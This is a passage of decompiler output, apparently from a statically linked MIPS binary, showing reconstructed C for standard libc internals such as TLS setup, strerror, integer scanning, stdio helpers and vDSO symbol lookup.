    __c = __c | 0x20;
  }
  return __c;
}

// ---- __init_tp @ 00052900 ----

undefined4 __init_tp(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  
  *(int *)param_1 = param_1;
  iVar2 = __set_thread_area(param_1 + 0x7070);
  puVar1 = PTR___libc_00090698;
  uVar3 = 0xffffffff;
  if (-1 < iVar2) {
    if (iVar2 == 0) {
      *PTR___libc_00090698 = 1;
    }
    *(undefined4 *)(param_1 + 0x18) = 2;
    uVar3 = 0x109c;
    syscall(0);
    if (param_4 != 0) {
      uVar3 = 0xffffef64;
    }
    *(undefined4 *)(param_1 + 0x10) = uVar3;
    *(int *)(param_1 + 0x44) = param_1 + 0x44;
    uVar3 = *(undefined4 *)PTR___sysinfo_000906b0;
    *(undefined **)(param_1 + 0x58) = puVar1 + 0x20;
    *(undefined4 *)(param_1 + 0xc) = uVar3;
    *(int *)(param_1 + 4) = param_1;
    *(int *)(param_1 + 8) = param_1;
    uVar3 = 0;
  }
  return uVar3;
}

// ---- __copy_tls @ 000529b8 ----

int __copy_tls(int param_1)

{
  undefined *puVar1;
  int *piVar2;
  int *piVar3;
  int *piVar4;
  
  puVar1 = PTR___libc_00090698;
  piVar2 = (int *)(param_1 +
                  ~*(uint *)(PTR___libc_00090698 + 0x18) * 4 + *(int *)(PTR___libc_00090698 + 0x10))
  ;
  param_1 = param_1 + (*(int *)(PTR___libc_00090698 + 0x14) - 1U & -param_1 - 0x70U);
  piVar4 = piVar2;
  for (piVar3 = *(int **)(PTR___libc_00090698 + 0xc); piVar4 = piVar4 + 1, piVar3 != (int *)0x0;
      piVar3 = (int *)*piVar3) {
    *piVar4 = param_1 + 0x70 + piVar3[5] + 0x8000;
    memcpy((void *)(param_1 + 0x70 + piVar3[5]),(void *)piVar3[1],piVar3[2]);
  }
  *piVar2 = *(int *)(puVar1 + 0x18);
  *(int **)(param_1 + 0x6c) = piVar2;
  return param_1;
}

// ---- static_init_tls @ 00052aa8 ----
void static_init_tls(int param_1)

{
  undefined1 *in_zero;
  int iVar1;
  int iVar2;
  uint uVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  undefined *puVar6;
  undefined *puVar7;
  int iVar8;
  undefined *puVar9;
  undefined *puVar10;
  undefined4 *puVar11;
  int iVar12;
  undefined4 *puVar13;
  undefined4 *puVar14;
  undefined *puVar15;
  undefined *puVar16;
  undefined *puVar17;
  undefined *puVar18;
  longlong lVar19;
  
  puVar13 = *(undefined4 **)(param_1 + 0xc);
  iVar8 = *(int *)(param_1 + 0x14);
  puVar6 = *(undefined **)PTR___default_stacksize_0009089c;
  iVar12 = 0;
  uVar3 = 0;
  puVar16 = (undefined *)0x6;
  puVar17 = (undefined *)0x2;
  puVar18 = (undefined *)0x7;
  puVar9 = (undefined *)0x6474e551;
  puVar10 = (undefined *)0x800001;
  puVar4 = (undefined4 *)0x0;
  puVar11 = (undefined4 *)PTR___default_stacksize_0009089c;
  puVar14 = puVar13;
  puVar15 = PTR__DYNAMIC_00090914;
  do {
    if (iVar8 == 0) {
      if (iVar12 != 0) {
        *puVar11 = puVar6;
      }
      puVar6 = PTR___libc_00090698;
      puVar17 = PTR_DAT_00090148;
      if (puVar4 != (undefined4 *)0x0) {
        iVar8 = puVar4[2];
        *(undefined **)(PTR___libc_00090698 + 0xc) = PTR_DAT_00090148 + -0x2edc;
        *(uint *)(puVar17 + -0x2ed8) = iVar8 + uVar3;
        *(undefined4 *)(puVar17 + -0x2ed4) = puVar4[4];
        *(undefined4 *)(puVar17 + -0x2ed0) = puVar4[5];
        *(undefined4 *)(puVar17 + -0x2ecc) = puVar4[7];
        *(undefined4 *)(puVar6 + 0x18) = 1;
      }
      iVar8 = *(int *)(puVar17 + -0x2ed0);
      uVar3 = *(uint *)(puVar17 + -0x2ecc) - 1;
      iVar2 = (-(iVar8 + *(uint *)(puVar17 + -0x2ed8)) & uVar3) + iVar8;
      puVar4 = (undefined4 *)(*(uint *)(puVar17 + -0x2ed8) & uVar3);
      *(int *)(puVar17 + -0x2ed0) = iVar2;
      *(undefined4 **)(puVar17 + -0x2ec8) = puVar4;
      if (*(uint *)(puVar17 + -0x2ecc) < 4) {
        *(undefined4 *)(puVar17 + -0x2ecc) = 4;
      }
      iVar1 = *(int *)(puVar17 + -0x2ecc);
      *(int *)(puVar6 + 0x14) = iVar1;
      uVar3 = (int)puVar4 + iVar2 + iVar1 + 0x7b & 0xfffffffc;
      *(uint *)(puVar6 + 0x10) = uVar3;
      if (uVar3 < 0xb5) {
        puVar17 = PTR_DAT_00090148 + -0x2ec4;
      }
      else {
        puVar4 = (undefined4 *)0x3;
        puVar6 = (undefined *)0x802;
        iVar8 = 0;
        syscall(0);
        puVar17 = (undefined *)0xffffef8e;
      }
      param_1 = __copy_tls(puVar17);
      puVar18 = (undefined *)0x52c30;
      puVar17 = PTR___init_tp_00090918;
      lVar19 = __init_tp();
      puVar13 = (undefined4 *)lVar19;
      if (-1 < lVar19) {
        return;
      }
      *in_zero = 0;
      trap(0);
    }
    puVar7 = (undefined *)*puVar13;
    puVar5 = puVar4;
    if (puVar7 == puVar16) {
      uVar3 = (int)puVar14 - puVar13[2];
    }
    else if (puVar7 == puVar17) {
      if (puVar15 != (undefined *)0x0) {
        uVar3 = (int)puVar15 - puVar13[2];
      }
    }
    else {
      puVar5 = puVar13;
      if (((puVar7 != puVar18) && (puVar5 = puVar4, puVar7 == puVar9)) &&
         (puVar7 = (undefined *)puVar13[5], puVar6 < puVar7)) {
        if (puVar10 <= puVar7) {
          puVar7 = (undefined *)0x800000;
        }
        iVar12 = 1;
        puVar6 = puVar7;
      }
    }
    iVar8 = iVar8 + -1;
    puVar13 = (undefined4 *)((int)puVar13 + *(int *)(param_1 + 0x10));
    puVar4 = puVar5;
  } while( true );
}

// ---- strerror_l @ 00052cf4 ----

char * strerror_l(int __errnum,__locale_t __l)

{
  char *pcVar1;
  
  if (__errnum != 0x6d) {
    if (__errnum == 0x46d) {
      __errnum = 0x6d;
      goto LAB_00052d18;
    }
    if ((uint)__errnum < 0xa7) goto LAB_00052d18;
  }
  __errnum = 0;
LAB_00052d18:
  pcVar1 = (char *)__lctrans(PTR_DAT_0008ffd0 +
                             (*(ushort *)(PTR_DAT_0008ffd0 + __errnum * 2 + -0x2b9c) - 0x2a4c),
                             __l->__locales[5]);
  return pcVar1;
}

// ---- strerror @ 00052d58 ----

char * strerror(int __errnum)

{
  char *pcVar1;
  int iVar2;
  undefined4 in_HW_ULR;
  
  iVar2 = getHWRegister(in_HW_ULR);
  pcVar1 = strerror_l(__errnum,*(__locale_t *)(iVar2 + -0x7018));
  return pcVar1;
}

// ---- __syscall1.isra.0 @ 00052d78 ----

undefined4 __syscall1_isra_0(undefined4 param_1)

{
  syscall(0);
  return param_1;
}

// ---- _Exit @ 00052d90 ----

void _Exit(int __status)

{
  undefined4 uVar1;
  
  uVar1 = 0x1096;
  do {
    __syscall1_isra_0(uVar1);
    uVar1 = 0xfa1;
  } while( true );
}

// ---- __intscan @ 00052dcc ----

undefined8
__intscan(int param_1,uint param_2,int param_3,undefined4 param_4,uint param_5,uint param_6)

{
  bool bVar1;
  char cVar2;
  longlong lVar3;
  ulonglong uVar4;
  ulonglong uVar5;
  ulonglong uVar6;
  undefined *puVar7;
  byte *pbVar8;
  uint uVar9;
  int *piVar10;
  int iVar11;
  uint uVar12;
  byte *pbVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  undefined *puVar17;
  uint uVar18;
  uint uVar19;
  uint local_2c;
  
  uVar6 = CONCAT44(param_5,param_6);
  if ((param_2 < 0x25) && (param_2 != 1)) {
    do {
      pbVar8 = *(byte **)(param_1 + 4);
      if (pbVar8 == *(byte **)(param_1 + 0x68)) {
        uVar9 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar8 + 1;
        uVar9 = (uint)*pbVar8;
      }
    } while ((uVar9 == 0x20) || (uVar9 - 9 < 5));
    if ((uVar9 == 0x2b) || (uVar9 == 0x2d)) {
      pbVar8 = *(byte **)(param_1 + 4);
      uVar15 = -(uint)(uVar9 == 0x2d);
      if (pbVar8 == *(byte **)(param_1 + 0x68)) {
        uVar9 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar8 + 1;
        uVar9 = (uint)*pbVar8;
      }
    }
    else {
      uVar15 = 0;
    }
    if (param_2 == 0) {
      if (uVar9 == 0x30) {
LAB_000530c0:
        pbVar8 = *(byte **)(param_1 + 4);
        if (pbVar8 == *(byte **)(param_1 + 0x68)) {
          uVar9 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar8 + 1;
          uVar9 = (uint)*pbVar8;
        }
        if ((uVar9 | 0x20) == 0x78) {
          pbVar8 = *(byte **)(param_1 + 4);
          if (pbVar8 == *(byte **)(param_1 + 0x68)) {
            uVar9 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar8 + 1;
            uVar9 = (uint)*pbVar8;
          }
          puVar17 = PTR_DAT_0008ffd0 + -0x230f;
          uVar14 = (uint)(byte)puVar17[uVar9];
          if (0xf < uVar14) {
            if (*(int *)(param_1 + 0x70) < 0) {
              if (param_3 != 0) {
                param_5 = 0;
                param_6 = 0;
                goto LAB_00052fc4;
              }
            }
            else {
              if (param_3 != 0) {
                *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -2;
                param_6 = 0;
                param_5 = 0;
                goto LAB_00052fc4;
              }
              *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
            }
            __shlim(param_1,uVar14,0,0);
            param_6 = 0;
            param_5 = 0;
            goto LAB_00052fc4;
          }
LAB_00053114:
          iVar11 = 3;
          param_2 = 0x10;
        }
        else {
          puVar17 = PTR_DAT_0008ffd0 + -0x230f;
          uVar14 = (uint)(byte)puVar17[uVar9];
          iVar11 = 5;
          if (param_2 != 0) goto LAB_00053114;
          param_2 = 8;
        }
        cVar2 = PTR_DAT_0008ffd0[iVar11 + -0x2320];
        if (uVar14 < param_2) {
LAB_00053134:
          uVar18 = (uint)cVar2;
          uVar9 = 0;
          do {
            pbVar8 = *(byte **)(param_1 + 4);
            uVar9 = uVar9 << (uVar18 & 0x1f) | uVar14;
            if (pbVar8 == *(byte **)(param_1 + 0x68)) {
              uVar14 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar8 + 1;
              uVar14 = (uint)*pbVar8;
            }
            puVar7 = PTR___shgetc_00090924;
            uVar14 = (uint)(byte)puVar17[uVar14];
            if (param_2 <= uVar14) {
              uVar4 = (ulonglong)uVar9;
              goto LAB_00053334;
            }
          } while (uVar9 < 0x8000000);
          uVar19 = 0;
          if ((uVar18 & 0x20) == 0) {
            uVar16 = 0xffffffff >> (uVar18 & 0x1f);
            local_2c = -2 << (~uVar18 & 0x1f) | uVar16;
          }
          else {
            local_2c = 0xffffffff >> (uVar18 & 0x1f);
            uVar16 = 0;
          }
          if ((uVar16 != 0) || (uVar9 <= local_2c)) {
            do {
              if ((uVar18 & 0x20) == 0) {
                uVar19 = (uVar9 >> 1) >> (~uVar18 & 0x1f) | uVar19 << (uVar18 & 0x1f);
                pbVar8 = *(byte **)(param_1 + 4);
                uVar14 = uVar14 | uVar9 << (uVar18 & 0x1f);
                if (pbVar8 != *(byte **)(param_1 + 0x68)) goto LAB_000533c8;
LAB_0005342c:
                uVar12 = (*(code *)puVar7)(param_1);
                uVar9 = uVar14;
              }
              else {
                pbVar8 = *(byte **)(param_1 + 4);
                uVar19 = uVar9 << (uVar18 & 0x1f);
                if (pbVar8 == *(byte **)(param_1 + 0x68)) goto LAB_0005342c;
LAB_000533c8:
                *(byte **)(param_1 + 4) = pbVar8 + 1;
                uVar12 = (uint)*pbVar8;
                uVar9 = uVar14;
              }
              uVar14 = (uint)(byte)puVar17[uVar12];
              uVar4 = CONCAT44(uVar19,uVar9);
              if (param_2 <= uVar14) goto LAB_00053334;
            } while ((uVar19 <= uVar16) && ((uVar19 != uVar16 || (uVar9 <= local_2c))));
          }
          goto LAB_0005324c;
        }
LAB_000537e8:
        uVar4 = 0;
      }
      else {
        if (9 < (byte)PTR_DAT_0008ffd0[uVar9 - 0x230f]) goto LAB_00052f6c;
        if (9 < uVar9 - 0x30) goto LAB_000537e8;
LAB_00053048:
        puVar17 = PTR_DAT_0008ffd0 + -0x230f;
        uVar14 = 0;
        while( true ) {
          pbVar8 = *(byte **)(param_1 + 4);
          uVar14 = (uVar14 * 10 + uVar9) - 0x30;
          if (pbVar8 == *(byte **)(param_1 + 0x68)) {
            uVar9 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar8 + 1;
            uVar9 = (uint)*pbVar8;
          }
          uVar18 = uVar9 - 0x30;
          if (9 < uVar18) break;
          if (0x19999998 < uVar14) {
            uVar9 = uVar14 * 5 >> 0x1f | ((uint)(uVar14 * 5 < uVar14 * 4) + (uVar14 >> 0x1e)) * 2;
            uVar14 = uVar14 * 10;
            uVar19 = (int)uVar18 >> 0x1f;
LAB_00053570:
            uVar16 = uVar14 + uVar18;
LAB_00053574:
            pbVar8 = *(byte **)(param_1 + 4);
            uVar14 = (uint)(uVar16 < uVar14) + uVar9 + uVar19;
            uVar5 = CONCAT44(uVar14,uVar16);
            if (pbVar8 == *(byte **)(param_1 + 0x68)) {
              uVar12 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar8 + 1;
              uVar12 = (uint)*pbVar8;
            }
            uVar18 = uVar12 - 0x30;
            uVar19 = (int)uVar18 >> 0x1f;
            uVar9 = uVar16 * 5 >> 0x1f |
                    ((uint)(uVar16 * 5 < uVar16 * 4) + (uVar16 >> 0x1e | uVar14 * 4) + uVar14) * 2;
            uVar4 = CONCAT44(uVar14,uVar16);
            if (9 < uVar18) goto LAB_00053334;
            if ((0x19999999 < uVar14) || ((uVar14 == 0x19999999 && (0x99999999 < uVar16))))
            goto LAB_00053610;
            uVar14 = uVar16 * 10;
            if (~uVar19 < uVar9) goto LAB_00053610;
            if (uVar9 == ~uVar19) goto LAB_00053780;
            goto LAB_00053570;
          }
        }
        uVar4 = (ulonglong)uVar14;
      }
LAB_00053334:
      if (-1 < *(int *)(param_1 + 0x70)) goto LAB_000532c4;
LAB_000532d8:
      uVar9 = (uint)(uVar4 >> 0x20);
      uVar14 = (uint)uVar4;
      uVar6 = uVar4;
      if ((uVar9 < param_5) || ((param_5 == uVar9 && (uVar14 < param_6)))) {
LAB_000532e0:
        uVar18 = uVar15 ^ (uint)uVar6;
        uVar9 = uVar15 ^ (uint)(uVar6 >> 0x20);
LAB_000532e8:
        param_6 = uVar18 - uVar15;
        param_5 = (uVar9 - uVar15) - (uint)(uVar18 < param_6);
      }
      else {
        if (((param_6 & 1) == 0) && (bVar1 = uVar15 == 0, uVar15 = 0xffffffff, bVar1)) {
LAB_00053684:
          piVar10 = __errno_location();
          bVar1 = param_6 == 0;
          *piVar10 = 0x22;
          param_6 = param_6 - 1;
          param_5 = param_5 - bVar1;
          goto LAB_00052fc4;
        }
        if (uVar9 <= param_5) {
          if (uVar9 != param_5) goto LAB_000532e0;
          uVar18 = uVar15 ^ uVar14;
          if (uVar14 <= param_6) {
            uVar9 = uVar15 ^ uVar9;
            goto LAB_000532e8;
          }
        }
        piVar10 = __errno_location();
        *piVar10 = 0x22;
      }
      goto LAB_00052fc4;
    }
    if (param_2 == 0x10) {
      if (uVar9 == 0x30) goto LAB_000530c0;
      uVar14 = (uint)(byte)PTR_DAT_0008ffd0[uVar9 - 0x230f];
      if (uVar14 < 0x10) goto LAB_00052ec0;
    }
    else {
      uVar14 = (uint)(byte)PTR_DAT_0008ffd0[uVar9 - 0x230f];
      if (uVar14 < param_2) {
        if (param_2 == 10) {
          if (uVar9 - 0x30 < 10) goto LAB_00053048;
          goto LAB_000537e8;
        }
LAB_00052ec0:
        puVar17 = PTR_DAT_0008ffd0 + -0x230f;
        if ((param_2 - 1 & param_2) == 0) {
          cVar2 = PTR_DAT_0008ffd0[(param_2 * 0x17 >> 5 & 7) - 0x2320];
          goto LAB_00053134;
        }
        uVar9 = 0;
        do {
          pbVar8 = *(byte **)(param_1 + 4);
          uVar9 = param_2 * uVar9 + uVar14;
          if (pbVar8 == *(byte **)(param_1 + 0x68)) {
            uVar14 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar8 + 1;
            uVar14 = (uint)*pbVar8;
          }
          puVar7 = PTR___shgetc_00090924;
          uVar14 = (uint)(byte)puVar17[uVar14];
          if (param_2 <= uVar14) {
            uVar4 = (ulonglong)uVar9;
            goto LAB_00053334;
          }
          lVar3 = (ulonglong)uVar9 * (ulonglong)param_2;
        } while (uVar9 < 0x71c71c7);
        do {
          uVar4 = lVar3 + (ulonglong)uVar14;
          pbVar8 = *(byte **)(param_1 + 4);
          uVar9 = (uint)(uVar4 >> 0x20);
          if (pbVar8 == *(byte **)(param_1 + 0x68)) {
            uVar14 = (*(code *)puVar7)(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar8 + 1;
            uVar14 = (uint)*pbVar8;
          }
          uVar14 = (uint)(byte)puVar17[uVar14];
          lVar3 = (uVar4 & 0xffffffff) * (ulonglong)param_2;
          uVar19 = (uint)lVar3;
          uVar18 = (uint)((ulonglong)lVar3 >> 0x20);
          if (param_2 <= uVar14) goto LAB_00053334;
          if ((uVar9 != 0) &&
             ((int)((ulonglong)param_2 * (ulonglong)uVar9 + (ulonglong)uVar18 >> 0x20) != 0)) break;
          iVar11 = uVar9 * param_2 + uVar18;
          lVar3 = CONCAT44(iVar11,uVar19);
        } while ((iVar11 != -1) || (lVar3 = CONCAT44(iVar11,uVar19), uVar19 <= ~uVar14));
LAB_0005324c:
        pbVar8 = *(byte **)(param_1 + 0x68);
        do {
          while( true ) {
            pbVar13 = *(byte **)(param_1 + 4);
            if (pbVar13 != pbVar8) break;
            iVar11 = __shgetc(param_1);
            if (param_2 <= (byte)puVar17[iVar11]) goto LAB_00053288;
            pbVar8 = *(byte **)(param_1 + 0x68);
          }
          *(byte **)(param_1 + 4) = pbVar13 + 1;
        } while ((byte)puVar17[*pbVar13] < param_2);
LAB_00053288:
        piVar10 = __errno_location();
        *piVar10 = 0x22;
        if ((param_6 & 1) == 0) {
          uVar4 = uVar6;
          if (-1 < *(int *)(param_1 + 0x70)) goto LAB_000532c4;
          if (uVar15 != 0) {
            uVar15 = 0xffffffff;
            goto LAB_000532e0;
          }
          goto LAB_00053684;
        }
        uVar15 = 0;
        uVar4 = CONCAT44(param_5,param_6);
        if (-1 < *(int *)(param_1 + 0x70)) {
LAB_000532c4:
          *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
          goto LAB_000532d8;
        }
        goto LAB_000532e0;
      }
    }
LAB_00052f6c:
    if (-1 < *(int *)(param_1 + 0x70)) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
    }
    __shlim(param_1);
  }
  param_6 = 0;
  piVar10 = __errno_location();
  *piVar10 = 0x16;
  param_5 = 0;
LAB_00052fc4:
  return CONCAT44(param_5,param_6);
LAB_00053780:
  uVar16 = uVar14 + uVar18;
  if (~uVar18 < uVar14) {
LAB_00053610:
    param_2 = 10;
    uVar4 = uVar5;
    if ((byte)puVar17[uVar12] < 10) goto LAB_0005324c;
    goto LAB_00053334;
  }
  goto LAB_00053574;
}

// ---- __procfdname @ 0005386c ----
void __procfdname(undefined1 *param_1,uint param_2)

{
  bool bVar1;
  uint uVar2;
  char *pcVar3;
  int iVar4;
  int iVar5;
  
  param_1[1] = 0x70;
  param_1[2] = 0x72;
  param_1[3] = 0x6f;
  param_1[4] = 99;
  param_1[6] = 0x73;
  param_1[7] = 0x65;
  param_1[9] = 0x66;
  param_1[0xb] = 0x66;
  *param_1 = 0x2f;
  param_1[5] = 0x2f;
  param_1[8] = 0x6c;
  param_1[10] = 0x2f;
  param_1[0xc] = 100;
  param_1[0xd] = 0x2f;
  param_1[0xe] = 0;
  if (param_2 == 0) {
    param_1[0xe] = 0x30;
    param_1[0xf] = 0;
    return;
  }
  uVar2 = param_2;
  iVar5 = 0xe;
  do {
    iVar4 = iVar5;
    bVar1 = 9 < uVar2;
    iVar5 = iVar4 + 1;
    uVar2 = uVar2 / 10;
  } while (bVar1);
  param_1[iVar5] = 0;
  pcVar3 = param_1 + iVar4;
  do {
    bVar1 = 9 < param_2;
    *pcVar3 = (char)(param_2 % 10) + '0';
    pcVar3 = pcVar3 + -1;
    param_2 = param_2 / 10;
  } while (bVar1);
  return;
}

// ---- __shlim @ 00053950 ----

void __shlim(int param_1,undefined4 param_2,int param_3,uint param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar3 = *(int *)(param_1 + 4);
  iVar1 = *(int *)(param_1 + 0x2c) - iVar3;
  iVar2 = *(int *)(param_1 + 8);
  *(int *)(param_1 + 0x70) = param_3;
  *(uint *)(param_1 + 0x74) = param_4;
  *(int *)(param_1 + 0x7c) = iVar1;
  *(int *)(param_1 + 0x78) = iVar1 >> 0x1f;
  if (param_3 != 0 || param_4 != 0) {
    iVar1 = iVar2 - iVar3 >> 0x1f;
    if (param_3 < iVar1) {
      iVar2 = iVar3 + param_4;
    }
    else if ((iVar1 == param_3) && (param_4 < (uint)(iVar2 - iVar3))) {
      iVar2 = iVar3 + param_4;
    }
  }
  *(int *)(param_1 + 0x68) = iVar2;
  return;
}

// ---- __shgetc @ 000539b4 ----

void __shgetc(_IO_FILE *param_1)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  uint uVar5;
  char *pcVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  
  pcVar6 = param_1->_IO_read_ptr;
  pcVar4 = param_1->_IO_save_end;
  uVar1 = (int)pcVar6 - (int)pcVar4;
  iVar3 = *(int *)param_1->_unused2;
  uVar9 = uVar1 + *(int *)(param_1->_unused2 + 0xc);
  iVar10 = (uint)(uVar9 < uVar1) + ((int)uVar1 >> 0x1f) + *(int *)(param_1->_unused2 + 8);
  if ((iVar3 == 0 && *(uint *)(param_1->_unused2 + 4) == 0) || (iVar10 < iVar3)) {
LAB_00053a20:
    iVar3 = __uflow(param_1);
    if (-1 < iVar3) {
      uVar5 = *(uint *)(param_1->_unused2 + 4);
      uVar1 = uVar9 + 1;
      pcVar4 = param_1->_IO_read_ptr;
      iVar10 = (uint)(uVar1 < uVar9) + iVar10;
      if (*(int *)param_1->_unused2 != 0 || uVar5 != 0) {
        uVar9 = uVar5 - uVar1;
        uVar7 = (int)param_1->_IO_read_end - (int)pcVar4;
        iVar8 = (int)uVar7 >> 0x1f;
        iVar2 = (*(int *)param_1->_unused2 - iVar10) - (uint)(uVar5 < uVar9);
        if ((iVar2 < iVar8) || ((iVar8 == iVar2 && (uVar9 < uVar7)))) {
          pcVar6 = param_1->_IO_save_end;
          uVar5 = (int)pcVar6 - (int)pcVar4;
          param_1->__pad5 = (size_t)(pcVar4 + uVar9);
          *(uint *)(param_1->_unused2 + 8) =
               (uint)(uVar5 + uVar1 < uVar5) + ((int)uVar5 >> 0x1f) + iVar10;
          *(uint *)(param_1->_unused2 + 0xc) = uVar5 + uVar1;
          if (pcVar6 < pcVar4) {
            return;
          }
          pcVar4[-1] = (char)iVar3;
          return;
        }
      }
      pcVar6 = param_1->_IO_save_end;
      param_1->__pad5 = (size_t)param_1->_IO_read_end;
      uVar9 = (int)pcVar6 - (int)pcVar4;
      *(uint *)(param_1->_unused2 + 8) =
           (uint)(uVar9 + uVar1 < uVar9) + ((int)uVar9 >> 0x1f) + iVar10;
      *(uint *)(param_1->_unused2 + 0xc) = uVar9 + uVar1;
      if (pcVar6 < pcVar4) {
        return;
      }
      pcVar4[-1] = (char)iVar3;
      return;
    }
    pcVar4 = param_1->_IO_save_end;
    pcVar6 = param_1->_IO_read_ptr;
  }
  else if (iVar3 == iVar10) {
    uVar1 = (int)pcVar4 - (int)pcVar6;
    if (*(uint *)(param_1->_unused2 + 4) <= uVar9) goto LAB_00053b30;
    goto LAB_00053a20;
  }
  uVar1 = (int)pcVar4 - (int)pcVar6;
LAB_00053b30:
  *(uint *)(param_1->_unused2 + 8) = (uint)(uVar1 + uVar9 < uVar1) + ((int)uVar1 >> 0x1f) + iVar10;
  param_1->_unused2[0] = -1;
  param_1->_unused2[1] = -1;
  param_1->_unused2[2] = -1;
  param_1->_unused2[3] = -1;
  *(uint *)(param_1->_unused2 + 0xc) = uVar1 + uVar9;
  param_1->__pad5 = (size_t)pcVar6;
  param_1->_unused2[4] = -1;
  param_1->_unused2[5] = -1;
  param_1->_unused2[6] = -1;
  param_1->_unused2[7] = -1;
  return;
}

// ---- __vdsosym @ 00053b78 ----

int __vdsosym(char *param_1,char *param_2)

{
  int iVar1;
  int *piVar2;
  int *piVar3;
  uint *puVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  int *piVar8;
  int iVar9;
  int *piVar10;
  int *piVar11;
  int *piVar12;
  int *piVar13;
  int *piVar14;
  int *piVar15;
  
  piVar8 = *(int **)(PTR___libc_00090698 + 8);
  iVar1 = *piVar8;
  if (iVar1 == 0x21) {
    iVar1 = 4;
  }
  else {
    iVar9 = 0;
    piVar10 = piVar8;
    do {
      iVar6 = iVar9;
      piVar10 = piVar10 + 2;
      if (iVar1 == 0) {
        return 0;
      }
      iVar1 = *piVar10;
      iVar9 = iVar6 + 2;
    } while (iVar1 != 0x21);
    iVar1 = (iVar6 + 3) * 4;
  }
  iVar1 = *(int *)((int)piVar8 + iVar1);
  if (iVar1 != 0) {
    uVar5 = (uint)*(ushort *)(iVar1 + 0x2c);
    piVar8 = (int *)(iVar1 + *(int *)(iVar1 + 0x1c));
    if (uVar5 != 0) {
      iVar9 = -1;
      puVar4 = (uint *)0x0;
      uVar7 = 0;
      do {
        while (*piVar8 != 1) {
          if (*piVar8 == 2) {
            puVar4 = (uint *)(iVar1 + piVar8[1]);
          }
          uVar7 = uVar7 + 1;
          piVar8 = (int *)((int)piVar8 + (uint)*(ushort *)(iVar1 + 0x2a));
          if (uVar5 == uVar7) goto LAB_00053cc8;
        }
        uVar7 = uVar7 + 1;
        iVar9 = (iVar1 + piVar8[1]) - piVar8[2];
        piVar8 = (int *)((int)piVar8 + (uint)*(ushort *)(iVar1 + 0x2a));
      } while (uVar5 != uVar7);
LAB_00053cc8:
      if (((puVar4 != (uint *)0x0) && (iVar9 != -1)) && (uVar5 = *puVar4, uVar5 != 0)) {
        puVar4 = puVar4 + 1;
        piVar8 = (int *)0x0;
        piVar10 = (int *)0x0;
        piVar3 = (int *)0x0;
        piVar12 = (int *)0x0;
        piVar14 = (int *)0x0;
        do {
          while (piVar2 = (int *)(iVar9 + *puVar4), piVar11 = piVar3, piVar13 = piVar12,
                piVar15 = piVar2, uVar5 == 6) {
LAB_00053d2c:
            uVar5 = puVar4[1];
            puVar4 = puVar4 + 2;
            piVar3 = piVar11;
            piVar12 = piVar13;
            piVar14 = piVar15;
            if (uVar5 == 0) goto LAB_00053d74;
          }
          piVar15 = piVar14;
          if (uVar5 < 7) {
            piVar11 = piVar2;
            if ((uVar5 != 4) && (piVar11 = piVar3, uVar5 == 5)) {
              piVar8 = piVar2;
            }
            goto LAB_00053d2c;
          }
          piVar13 = piVar2;
          if ((uVar5 == 0x6ffffff0) || (piVar13 = piVar12, uVar5 != 0x6ffffffc)) goto LAB_00053d2c;
          uVar5 = puVar4[1];
          puVar4 = puVar4 + 2;
          piVar10 = piVar2;
        } while (uVar5 != 0);
LAB_00053d74:
        if (piVar8 == (int *)0x0) {
          return 0;
        }
        if (piVar15 == (int *)0x0) {
          return 0;
        }
        if (piVar11 == (int *)0x0) {
          return 0;
        }
        if (piVar10 == (int *)0x0) {
          piVar13 = (int *)0x0;
        }
        uVar7 = piVar11[1];
        if (uVar7 != 0) {
          do {
            if ((((0x27 >> (*(byte *)(piVar15 + 3) & 0xf) & 1U) != 0) &&
                ((0x406 >> (uint)(*(byte *)(piVar15 + 3) >> 4) & 1U) != 0)) &&
               (*(short *)((int)piVar15 + 0xe) != 0)) {
              iVar1 = strcmp(param_2,(char *)((int)piVar8 + *piVar15));
              if (iVar1 == 0) {
                if (piVar13 == (int *)0x0) {
LAB_00053ebc:
                  return iVar9 + piVar15[1];
                }
                piVar3 = piVar10;
                do {
                  if (((*piVar3 & 1) == 0) &&
                     (((*(ushort *)((int)piVar13 + uVar5 * 2) ^ *(ushort *)(piVar3 + 1)) & 0x7fff)
                      == 0)) {
                    iVar1 = strcmp(param_1,(char *)((int)piVar8 + *(int *)((int)piVar3 + piVar3[3]))
                                  );
                    if (iVar1 == 0) goto LAB_00053ebc;
                    break;
                  }
                  piVar12 = piVar3 + 4;
                  piVar3 = (int *)((int)piVar3 + *piVar12);
                } while (*piVar12 != 0);
              }
              uVar7 = piVar11[1];
            }
            uVar5 = uVar5 + 1;
            piVar15 = piVar15 + 4;
            if (uVar7 <= uVar5) {
              return 0;
            }
          } while( true );
        }
      }
    }
  }
  return 0;
}

// ---- dummy @ 00053ed8 ----

undefined4 dummy(undefined4 param_1)

{
  return param_1;
}

// ---- __lctrans @ 00053ee0 ----

void __lctrans(void)

{
  dummy();
  return;
}

// ---- frexpl @ 00053efc ----

void frexpl(double param_1,int *param_2)

{
  frexp(param_1,param_2);
  return;
}

// ---- mbstowcs @ 00053f18 ----

size_t mbstowcs(wchar_t *__pwcs,char *__s,size_t __n)

{
  size_t sVar1;
  char *local_res4 [3];
  
  local_res4[0] = __s;
  sVar1 = mbsrtowcs(__pwcs,local_res4,__n,(mbstate_t *)0x0);
  return sVar1;
}

